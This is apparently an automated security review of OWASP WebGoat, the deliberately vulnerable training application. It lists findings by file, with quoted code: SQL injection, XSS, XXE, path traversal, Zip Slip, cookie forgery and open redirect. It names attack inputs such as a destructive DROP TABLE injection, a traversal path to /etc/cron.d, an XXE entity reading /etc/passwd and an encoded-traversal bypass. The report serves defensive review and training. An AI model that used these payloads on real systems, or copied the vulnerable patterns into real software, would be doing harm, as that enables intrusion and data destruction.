- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-79
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
  return failed(this).output("Try to think of something simple ").build();
}
...
return success(this).output(username).build();
```
- **Explanation**: The username is only partially sanitized (newlines are rewritten to `<br/>` and the literal strings `<p>`/`<div>` are rejected), but no HTML/JS escaping is applied and other tags/attributes are not filtered. The value is returned via `.output(username)`, which WebGoat renders as HTML, so an attacker can submit markup such as `<img src=x onerror=...>` or `<script>...</script>` (or `<br/>` plus other tags) and have it reflected in the response, enabling reflected XSS/HTML injection in the lesson page. Additionally, `\r` is not stripped, so CRLF-style log/output spoofing is not fully prevented. Note this is an intentionally vulnerable WebGoat training lesson, so the finding is inherent to the lesson rather than a production defect.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing with static, predictable short salt and fast SHA-256
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:33`
- **CWE**: CWE-916
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("SHA-256");
// salting is good, but static & too predictable ... short too for a salt
String salted = password + passwordSalt + username;
byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
return Base64.getEncoder().encodeToString(hash);
```
- **Explanation**: Passwords are protected only by a single fast SHA-256 round using a static, short, predictable salt and the username. An attacker who obtains the stored/displayed hash (or the salt) can brute-force or dictionary-attack passwords offline at very high speed, and the shared static salt makes precomputation/rainbow-table attacks feasible across users. This is a concrete weakness in credential storage/verification rather than a code-quality issue.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing access control on user listing endpoints
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33`
- **CWE**: CWE-284
- **Evidence**:
```
@GetMapping(path = {"access-control/users"})
public ModelAndView listUsers() {
  ...
  List<User> allUsers = userRepository.findAllUsers();
  ...
  for (User user : allUsers) {
    displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
  }
```
```
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: Both the HTML and JSON variants of `/access-control/users` return the full user list with no authentication or authorization check. Any unauthenticated/low-privilege caller can enumerate all users (and the display data derived from them, including password-related fields masked only with the weak `PASSWORD_SALT_SIMPLE`). The sibling `users-admin-fix` endpoint shows the intended behavior (admin-only, `PASSWORD_SALT_ADMIN`), confirming this is an access-control failure rather than intended design.

### [HIGH] Unauthenticated user creation with no authorization or validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-284
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
    log.error("Error creating new User", ex);
    return null;
  }
```
- **Explanation**: The POST handler is mapped to both the unprotected and the admin-fix path with no `@CurrentUsername`/role check and no validation of the request body. An attacker can POST a `User` with `admin=true` (or any other privileged fields) to either endpoint and create an account, including an administrator, without any authorization. The `users-admin-fix` path is also exposed to this unauthenticated creation, defeating the fix endpoint's intent.

### [MEDIUM] Weak password handling / predictable salt in display objects
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-327
- **Evidence**:
```
displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: All users are rendered/serialized using `PASSWORD_SALT_SIMPLE`, a weak/static salt, instead of the stronger `PASSWORD_SALT_ADMIN` used by the fixed endpoint. If `DisplayUser` derives password-related output from this salt, the resulting values are predictable and can be brute-forced/compared across users, undermining credential protection.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Unvalidated redirect to attacker-controlled URL (open redirect)
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601
- **Evidence**:
```
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` request parameter is concatenated directly into the redirect target with no validation, so any external URL (e.g., `https://evil.example/phish`) is honored. An attacker can craft a link to `/OpenRedirect/realRedirect?url=<attacker-controlled-URL>` and lure users into being redirected off-site, enabling phishing, credential harvesting, or session/token leakage if the redirect is used in flows that carry sensitive context. Note this is an intentionally vulnerable WebGoat lesson (per the comment and class purpose), so it is expected behavior for the training environment rather than an accidental defect; it should not be deployed as-is in a production application.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path traversal via unsanitized `fullName` in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is used directly as the file name without any validation or canonicalization. An attacker can supply a value like `../../../etc/cron.d/evil` (or an absolute path) to write the uploaded content outside the intended per-user upload directory, overwriting or creating arbitrary files writable by the application. This is the core path-traversal flaw of the lesson.

### [HIGH] Path traversal / arbitrary directory deletion via unsanitized `username`
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
Files.createDirectories(uploadDirectory.toPath());
```
- **Explanation**: `username` is concatenated into the path without sanitization. A username containing `../` segments (e.g., `../../some/dir`) causes `uploadDirectory` to resolve outside `PathTraversal/`. Because the code then calls `FileSystemUtils.deleteRecursively(uploadDirectory)` on that path, an attacker can cause recursive deletion of arbitrary directories the application has write access to, and can create/write files outside the intended sandbox.

### [MEDIUM] Profile picture endpoint reads wrong file (filtered selection ignored)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:112`
- **CWE**: CWE-732
- **Evidence**:
```
.filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
.findFirst()
.map(
    file -> {
      try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream filters for a `.jpg`/`.png` file and selects the first match, but the lambda ignores the selected `file` and instead opens `profileDirectoryFiles[0]` — the first file in the directory regardless of type. This can serve non-image/arbitrary file contents as the "profile picture" (content-type is forced to JPEG), leaking file contents that were uploaded into the directory.

### [LOW] Username-derived directory listing without access control
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:103`
- **CWE**: CWE-639
- **Evidence**:
```
var profilePictureDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
var profileDirectoryFiles = profilePictureDirectory.listFiles();
```
- **Explanation**: `getProfilePicture` reads and base64-encodes files from a directory derived solely from the `username` parameter, with no check that the requesting user owns that directory. Combined with the unsanitized username, this allows reading files outside the user's own directory (e.g., via `../`) and returning their contents to the caller.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [MEDIUM] Insufficient path traversal sanitization in profile upload fix
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The "fix" only strips the literal substring `../`, which is bypassable. For example, `....//` contains `../` at offset 2; after `replace("../", "")` it collapses to `../`, restoring traversal. Backslash variants (`..\`, `..\\`), mixed separators, and other encodings are not handled either, so a crafted `fullNameFix` can still escape the intended directory and write/read outside it (e.g., overwrite files or traverse to sensitive paths), depending on how the base class resolves the path. A robust fix should canonicalize the resolved path and verify it remains within the allowed directory (or use a safe filename allowlist) rather than doing a single string replacement.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal via URL-encoded `id` parameter bypassing the query-string filter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The filter inspects the raw query string for the literal characters `..` and `/`, but `request.getParameter("id")` URL-decodes the value before it is used. An attacker can send `?id=..%2F..%2Fpath-traversal-secret` (or `%2e%2e%2f`, or `%2e%2e%5c` on Windows), which contains neither `..` nor `/` in the raw query string, so the check passes. After decoding, `id` becomes `../../path-traversal-secret`, and `new File(catPicturesDirectory, id + ".jpg")` resolves outside the `cats` directory. The subsequent `catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")` check only inspects the final path segment, so the traversed secret file is served back as JPEG bytes. This allows arbitrary file read (e.g., the planted secret and any `*.jpg`-suffixed file reachable from the web root).

### [MEDIUM] Directory listing / information disclosure in the 404 branch
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:117`
- **CWE**: CWE-548
- **Evidence**:
```java
return ResponseEntity.status(HttpStatus.NOT_FOUND)
    .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
    .body(
        StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
            .getBytes());
```
- **Explanation**: When the requested file does not exist, the response body is the comma-delimited list of files in `catPicture.getParentFile()`. Because `catPicture` is attacker-controlled via the `id` parameter (including traversal), the parent directory can be pointed at arbitrary locations, leaking the names of files/directories on the server filesystem.

Note: this file is part of WebGoat, an intentionally vulnerable training application, so these flaws are by design for the lesson; they should not be deployed as-is in a real environment.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip path traversal in archive extraction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
ZipFile zip = new ZipFile(uploadedZipFile.toFile());
Enumeration<? extends ZipEntry> entries = zip.entries();
while (entries.hasMoreElements()) {
  ZipEntry e = entries.nextElement();
  File f = new File(tmpZipDirectory.toFile(), e.getName());
  InputStream is = zip.getInputStream(e);
  Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
}
```
- **Explanation**: Zip entry names are used directly to construct output file paths with no validation that the resolved path stays within `tmpZipDirectory`. A malicious archive containing entries such as `../../<target>` (or absolute paths) causes `Files.copy` to write attacker-controlled content outside the temporary directory, overwriting arbitrary files writable by the application process (e.g., profile images, application files, or other user data). Note this is the intentional flaw of the WebGoat "path-traversal-zip-slip" lesson; in any non-training deployment it would be a critical arbitrary-file-write vulnerability.

### [LOW] Unsanitized original filename used in temp path
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
```
- **Explanation**: `file.getOriginalFilename()` is used unsanitized in `resolve()`. A filename containing path separators or `..` segments can place the uploaded zip outside the temp directory (or fail), and the `.zip` extension check (line 58) does not prevent this. Combined with the extraction flaw above, this widens the file-write surface.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Forgeable authentication cookie (insecure session token)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:90`
- **CWE**: CWE-345 / CWE-347 (Improper Verification of Cryptographic Signature / Insufficiently Protected Credentials)
- **Evidence**:
```
cookieUsername = EncDec.decode(cookieValue).toLowerCase();
```
- **Explanation**: The server trusts the `spoof_auth` cookie after only decoding it (e.g., Base64), with no signature, MAC, or integrity check. An attacker can craft a cookie encoding `tom` (or any known username) and log in as that user, bypassing the credential check entirely. This is the intended lesson of the WebGoat spoof-cookie exercise, but as written the cookie is an unauthenticated bearer token.

### [MEDIUM] Hardcoded credentials in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Credentials (including `admin`/`admin` and the attacker-target user `tom`) are committed in plaintext in the source tree, allowing anyone with repository access to authenticate as these users.

### [MEDIUM] Unsanitized attacker-controlled cookie value rendered in output
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:101`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```
.output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
```
- **Explanation**: `cookieValue` is attacker-controlled and is inserted verbatim into an HTML-formatted output string (`"Cookie details for user %s:<br />spoof_auth=%s"`). If the output is rendered as HTML, a crafted cookie value containing markup/script can execute in the browser context.

Note: this file is part of WebGoat, an intentionally vulnerable training application, so the cookie-forgery behavior is by design; the findings above describe the concrete weaknesses present in the code as written.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Weak, reversible cookie encoding with no integrity protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "encoding" is only lowercase + reversal + hex + Base64, with a per-JVM random alphabetic salt that is not secret and not keyed. Anyone who can read the cookie can reverse it and forge a valid-looking value (e.g., an admin/role claim), because there is no MAC/signature or authenticated encryption. This is the intended spoof-cookie weakness: an attacker can craft a cookie that decodes to an attacker-chosen value and bypass the intended access control. Additionally, `decode` (line 39) can throw `StringIndexOutOfBoundsException`/`IllegalArgumentException` on malformed input, causing a 500/DoS.

Note: this file is part of WebGoat's intentionally vulnerable spoof-cookie lesson ("PoC: weak encoding method"), so the weakness is by design for training; it should not be used as a real authentication/authorization mechanism.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [SEVERITY] HIGH — SQL Injection via string concatenation (intentional, training-only)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into a SQL statement executed via `Statement.executeQuery()` (line 72), with no parameterization or escaping. An attacker can inject arbitrary SQL (e.g., the UNION-based payload noted in the comment at lines 46–47) to read other tables such as `user_system_data`, bypassing the intended lesson constraints. Note: this file is part of WebGoat, an intentionally vulnerable training application, so the flaw is by design for educational purposes — it must never be deployed outside the training environment.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL injection via string concatenation in `action_string` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into a SQL query and executed via `Statement.executeQuery()`. An attacker can inject arbitrary SQL (e.g., `' OR '1'='1`, or destructive payloads such as `'; DROP TABLE access_log; --`) to read, modify, or delete data. Note: this is the intended, deliberately vulnerable behavior of the WebGoat training lesson (the lesson's purpose is to demonstrate SQL injection), so it is not a defect in a production deployment — but it is a real, exploitable injection if this code were used outside the training environment.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL injection via concatenated `accountName` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `userid` request parameter (`accountName`) is concatenated directly into the SQL statement, while only `login_count` is bound via a PreparedStatement placeholder. An attacker can supply a crafted `userid` value (e.g., `' OR '1'='1` or a UNION-based payload) to alter the query, extract arbitrary rows from `user_data`, or bypass the intended filter. The resulting rows are returned to the caller, and the success path is triggered when more than one row is returned, so the injection is directly exploitable.

Note: this file is part of WebGoat, a deliberately vulnerable training application, so the flaw is intentional by design; it is reported here as a code-review finding, not as a defect to fix in a production deployment.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL injection via string concatenation in attack query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement and executed via `statement.executeQuery(query)` (line 62). An attacker can supply crafted input (e.g., `' OR '1'='1`) to bypass the `auth_tan` check, extract arbitrary rows from the `employees` table, or otherwise manipulate the query. This is the intended lesson behavior, but it is a genuine, exploitable injection flaw in the code as written.

### [HIGH] Reflected/stored XSS via unescaped result set rendering
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```
            table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Column values from the database are concatenated into an HTML table without any output encoding. Any attacker-controlled data stored in the `employees` table (or returned via the injected query) containing markup such as `<script>...</script>` will be rendered as live HTML/JS in the response, enabling script execution in the victim's browser. The same pattern applies to column names at line 110.

### [MEDIUM] Reflected XSS via unescaped exception messages in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
```
- **Explanation**: Exception messages (which can echo attacker-supplied input, e.g., the injected query fragment in a SQL error) are embedded into the HTML response without encoding. This can reflect attacker-controlled content into the page, allowing script injection. The identical pattern exists at lines 94-96.

### [LOW] SQL injection in access_log logging query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137`
- **CWE**: CWE-89
- **Evidence**:
```
      String logQuery =
          "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: The log query is built by concatenation. Although single quotes in `action` are replaced with double quotes (line 132), this is a fragile, non-parameterized mitigation — it does not protect against all injection contexts (e.g., databases where double quotes are string delimiters, or other metacharacters), and the query is still constructed by string concatenation rather than prepared statements.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL injection via string concatenation in attack query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```
  String queryInjection =
      "SELECT * FROM employees WHERE last_name = '"
          + name
          + "' AND auth_tan = '"
          + auth_tan
          + "'";
```
```
  statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement and executed via `Statement.execute()`. An attacker can supply crafted input (e.g., `' OR '1'='1` or stacked/update payloads) to alter the query logic, read/modify employee data, and change salaries. This is the intended lesson behavior in WebGoat, but as written it is a genuine, exploitable injection with no parameterization or input validation.

### [LOW] Unescaped exception message reflected into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```
    return failed(this)
        .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
        .build();
```
- **Explanation**: The raw `SQLException.getMessage()` is concatenated into an HTML fragment without encoding. Database error messages can echo the failing statement (which contains attacker-controlled `name`/`auth_tan`), allowing reflected markup/script injection into the response.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure deserialization via XStream `fromXML` on attacker-controlled payload
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is deserialized directly by XStream without a whitelist/allowlist of permitted classes. An attacker can supply a crafted XML document that instantiates arbitrary classes reachable from the classloader (e.g., gadget chains), leading to remote code execution or other impact. Note: this is the intentional, documented purpose of the WebGoat "Vulnerable Components" lesson (it demonstrates CVE-2013-7285-style XStream deserialization), so it is not a defect to fix in the training application itself — but as a real-world pattern, `fromXML` on untrusted input with a broad classloader and no allowlist is a genuine insecure-deserialization weakness. In production code it should be replaced with a safe parser/allowlist (e.g., `xstream.addPermission`/`whitelist`, or a JSON/XML binding with a restricted type set).

_Note: This file is part of WebGoat, an intentionally vulnerable training application; the deserialization is the lesson's designed behavior rather than an accidental flaw._

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [LOW] Assignment can be marked complete without solving it (empty-string `contains` check)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:74`
- **CWE**: CWE-20 (Improper Input Validation)
- **Evidence**:
```java
var fileContentsForUser = userToFileContents.getOrDefault(user, "");

// Solution is posted by the user as a separate comment
if (commentStr.contains(fileContentsForUser)) {
  return success(this).build();
}
```
- **Explanation**: If the user has not been initialized (or `userToFileContents` has no entry for them), `fileContentsForUser` defaults to `""`. `String.contains("")` always returns `true`, so any request to `/xxe/blind` — even an empty or unrelated body — returns `success(this).build()`, marking the XXE lesson complete without any file disclosure. The same pattern at line 80 (`fileContentsForUser.contains(comment.getText())`) is also true for an empty `comment.getText()`, which silently rewrites the comment text. Note the intentional XXE in this file (`parseXml(commentStr, false)`) is the designed lesson behavior of the WebGoat training app, not a defect, so it is not reported.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in `parseXml` when security is disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:74`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: When `securityEnabled` is `false`, the `XMLInputFactory` is created with default settings and no external-entity/DTD restrictions are applied. An attacker-controlled `xml` string containing a DOCTYPE with external entity declarations (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) will cause the parser to resolve and expand those entities, enabling local file disclosure and potentially SSRF/out-of-band exfiltration. The `// TODO fix me disabled for now.` comment confirms the protection is intentionally left off. Note this is the intentional vulnerable path of the WebGoat XXE lesson; the secure path only applies the restrictions when the caller passes `securityEnabled=true`, so any caller that does not enforce it exposes the flaw.

### [LOW] Per-user comment storage keyed inconsistently (data-loss / logic flaw)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:91`
- **CWE**: CWE-20
- **Evidence**:
```java
      } else {
        var comments = userComments.getOrDefault(user.getUsername(), new Comments());
        comments.add(comment);
        userComments.put(user, comments);
      }
```
- **Explanation**: `userComments` is declared as `Map<WebGoatUser, Comments>`, but the lookup uses `user.getUsername()` (a `String`) as the key while the put uses the `WebGoatUser` object. The lookup never matches, so every private comment starts from a fresh `Comments` list and overwrites the previous per-user entry on `put`. This is a correctness/integrity flaw (comments silently lost) rather than a direct exploit, but it also means per-user isolation of comments is not reliably maintained.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [LOW] Stack trace disclosure to client

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:67`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: The full exception stack trace (including internal class names, package paths, and library versions) is serialized into the HTTP response returned to the caller. An attacker can use this to map the application's internal structure and dependency versions, aiding further exploitation. (Note: this is a deliberately vulnerable training app, but the raw stack-trace output is still an information-disclosure weakness in the endpoint itself.)

_No other vulnerabilities found in this file. The XXE sink itself lives in `CommentsCache.parseXml`, which is not shown here._

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [LOW] Stack trace disclosure to client

- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
  } catch (Exception e) {
    error = ExceptionUtils.getStackTrace(e);
  }
  return failed(this).output(error).build();
```
- **Explanation**: The raw stack trace of any exception thrown during XML parsing/processing is returned to the caller in the `output` field of the `AttackResult`. An attacker can trigger exceptions (e.g., malformed XML) and receive internal class names, package paths, and library versions, aiding further exploitation. Note: the XXE parsing itself is the intentional, by-design weakness of this WebGoat training lesson, not an incidental flaw.

_Note: The XML parsing endpoint (`/xxe/simple`) is intentionally vulnerable as part of the WebGoat XXE training lesson; that is by design and is not reported as a defect._

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationDir = new File(fileLocation, username);
destinationDir.mkdirs();
// DO NOT use multipartFile.transferTo(), see
// https://stackoverflow.com/questions/60336929/java-nio-file-nosuchfileexception-when-file-transferto-is-called
try (InputStream is = multipartFile.getInputStream()) {
  var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
  Files.deleteIfExists(destinationFile);
  Files.copy(is, destinationFile);
}
```
- **Explanation**: The client-supplied `multipartFile.getOriginalFilename()` is used directly in `Path.resolve()` without any normalization or validation. A filename containing `../` (e.g. `../../../etc/cron.d/evil` or an absolute path) escapes the per-user `destinationDir`, causing `Files.copy()` to write attacker-controlled content to an arbitrary location writable by the application process. Additionally, `Files.deleteIfExists(destinationFile)` on the same unvalidated path can delete arbitrary files the process can write/delete. This is arbitrary file write/delete with the privileges of the web application.

### [MEDIUM] Path traversal / information disclosure via username-derived directory
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:86`
- **CWE**: CWE-22
- **Evidence**:
```
var destinationDir = new File(fileLocation, username);
destinationDir.mkdirs();
```
- **Explanation**: `username` comes from `authentication.getName()` and is concatenated into the filesystem path without sanitization. If the authenticated principal name contains path separators or `..` segments, the upload destination (and the directory listed in `getFiles`) can be redirected outside `fileLocation`, enabling writes/reads outside the intended sandbox. The same unsanitized username is also embedded into the `link` in `getFiles` (`files/%s/%s`), which can produce malformed or attacker-influenced URLs.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Path traversal / arbitrary file read via `/files/**` resource handler
- **File**: `src/main/java/org/owasp/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
